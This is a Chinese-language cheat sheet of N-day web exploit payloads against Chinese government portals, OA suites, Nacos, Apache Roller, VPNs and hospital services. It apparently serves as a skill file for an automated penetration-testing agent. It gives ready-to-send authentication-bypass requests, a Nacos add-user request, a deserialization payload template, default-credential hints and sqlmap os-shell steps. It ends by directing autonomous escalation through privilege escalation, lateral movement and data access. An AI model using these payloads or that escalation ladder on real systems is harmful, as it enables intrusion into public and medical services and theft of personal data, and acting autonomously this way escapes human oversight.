# 国内 Web N-day 载荷速查（实战已验证版，仅授权目标使用）

> 全部来自真实授权任务中验证过的载荷形状。版本指纹先对（oa-cms-fingerprint 技能），再套对应载荷，命中即按对抗自检流程二次验证。

## jPaas 政务站群（某省政务云系）
```http
# XFH 域名绑定绕过（跨租户渲染/访问，家族批量出现）
GET /api-gateway/<组件路径>/front/....do?formId=<绑定formId> HTTP/1.1
Host: <目标站>
X-Forwarded-Host: <绑定的原始域名>
# 无头 403 "域名不匹配" → 加单头 200 = 绕过实锤；换 Host 同源站再渲染做 md5 全等对照
```
- 关联缺陷：`build/unit` 形状接口零认证渲染、webId 无归属校验、paramJson 弱类型
- 变体：X-Forwarded-For / Host / X-Original-Host / X-Rewrite-URL 逐个试

## 泛微 e-cology
- 未授权 SQL 注入（CVE-2025-71434 形状）：`/api/...` 系接口带注入点 → sqlmap --batch → os-shell 尝试
- `/weaver/bsh.servlet.BshServlet` Beanshell（老版本）
- `/workflow/...` 历史注入；`/mobile/dbconfigreader.jsp` 数据库配置读取（老）
- log 泄露：`/logs/`、`/weaver/ecode/...`

## 致远 OA（Seeyon）
- `POST /seeyon/ajax.do?method=ajaxAction&managerName=...` 未授权调用
- session 泄露：`/seeyon/htmloffice/...` 历史
- A8 三官方模板注入历史点

## 用友
- NC：`/servlet/~baseapp/...` 反序列化历史
- GRP-U8：`/servlet/...` SQL 注入历史（group U8R210 系）

## 若依（RuoYi）
- 默认 admin/REDACTED；Druid `/druid/index.html`（session 劫持）；SNailJob 执行器
- 定时任务 SQL 注入→thymeleaf RCE 链

## Nacos
```http
GET //nacos/v1/auth/users?pageNo=1&pageSize=9     # // 绕过鉴权（双斜杠）
GET /nacos/v1/auth/users?pageNo=1 -H 'serverIdentity: identity'  # header 绕过
POST /nacos/v1/auth/users -d username=x&password=x  # 加用户（绕过后）
```

## Apache Roller XML-RPC（CVE-2026-82384 形状）
```http
POST /roller/roller-services/xmlrpc
Content-Type: text/xml
<methodCall xmlns:ex="http://ws.apache.org/xmlrpc/namespaces/extensions">
<methodName>probe.bogus</methodName>
<params><param><value><ex:serializable>{BASE64_CB1_CHAIN}</ex:serializable></value></param></params>
</methodCall>
```
- 条件：enabledForExtensions=true + classpath 有 commons-beanutils → CB1 链
- 验证：唯一 marker 回调（curl/wget 双发）+ 监听日志唯一命中
- 响应 faultString=InvocationTargetException = 链已执行

## phpyn 人才系统（phpyun）
- 未授权 PII：`/index.php?m=tiny` 普工专区姓名+电话
- ajaxreg 用户名枚举：`POST c=register&a=ajaxreg (username=X)` errcode 差异
- 验证码三连（ddddocr 投票/错码不消耗/拉码不限次）→ 注册全自动化（注册即登录态）
- 找回密码通道逐个试：短信(107 未配置)/邮箱(108 未开启)/申诉(先验用户名存在)

## 深信服 SSL VPN
- 客户端版本画像：`GET /por/component.csp` → grep CSCLIENT/SangforPromote 版本 → 安装包 Last-Modified
- 版本线 → 已知 N-day 端点：`/por/newlerate.csp` 等逐个探（404=该版本无此载体）
- 登录口：验证码+客户端握手流常阻断自动爆破 → 转版本画像路线

## Django
- DEBUG=True：任意 404 页 → 完整 URLconf + 设置（SECRET_KEY/DB）→ 直接枚举全路由
- 管理面 /admin 弱口令

## 某县级市 appToken（自研协议形）
- 前端 bundle 模块 6b1e/19b1/b775 → mode3 协议（X25519+Ed25519+HKDF+AES-GCM）还原
- 签发端点 `/otsp-system/japi/v3/sys/app/account/handshake` + `/issue` 匿名 → 2 发拿合法 appToken
- 传输加密对持有 bundle 密钥的攻击者 = 混淆

## 永中/互联网医院形（appToken 授权形同虚设）
- 端点扫描：26 个 otsp-* 微服务 × /japi/v1 端点全枚举
- 找无 accessToken 注解的端点（如验证码登录链）→ 匿名直达

## 深化规约
命中即按 [1-deep-exploit-autonomous] 的阶梯自主深化：L3 信息收集→L4 提权→L5 横向→L6 数据，全程留证（原始请求/响应/marker 归因），写回 fact 与 finding。
